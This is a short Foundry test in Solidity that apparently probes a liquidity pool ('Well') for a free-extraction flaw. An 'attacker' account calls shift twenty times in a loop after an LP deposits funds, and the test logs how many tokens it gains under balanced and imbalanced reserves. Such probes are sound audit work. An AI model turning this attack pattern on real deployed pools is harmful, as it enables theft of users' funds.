// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "./Defaults.sol";

contract Probe is Test, Defaults {
    function _run(uint256 a0, uint256 a1, uint256 n) internal {
        (WellUpgradeable well, IERC20[] memory tokens) = _deployDefaults();
        address lp = makeAddr("lp");
        address attacker = makeAddr("attacker");
        MockToken(address(tokens[0])).mint(lp, a0);
        MockToken(address(tokens[1])).mint(lp, a1);
        vm.startPrank(lp);
        tokens[0].approve(address(well), type(uint256).max);
        tokens[1].approve(address(well), type(uint256).max);
        uint256[] memory amts = new uint256[](2);
        amts[0] = a0; amts[1] = a1;
        well.addLiquidity(amts, 0, lp, type(uint256).max);
        vm.stopPrank();
        uint256 got0; uint256 got1;
        vm.startPrank(attacker);
        for (uint256 k; k < n; k++) {
            try well.shift(tokens[1], 0, attacker) returns (uint256 o) { got1 += o; } catch {}
            try well.shift(tokens[0], 0, attacker) returns (uint256 o) { got0 += o; } catch {}
        }
        vm.stopPrank();
        emit log_named_uint("got0", got0);
        emit log_named_uint("got1", got1);
        emit log_named_uint("bal0", tokens[0].balanceOf(attacker));
        emit log_named_uint("bal1", tokens[1].balanceOf(attacker));
    }
    function test_bal() public { _run(1000e18, 1000e18, 20); }
    function test_imb() public { _run(1000e18, 1300e18, 20); }
    function test_imb2() public { _run(1234567e18, 2345678e18, 20); }
}
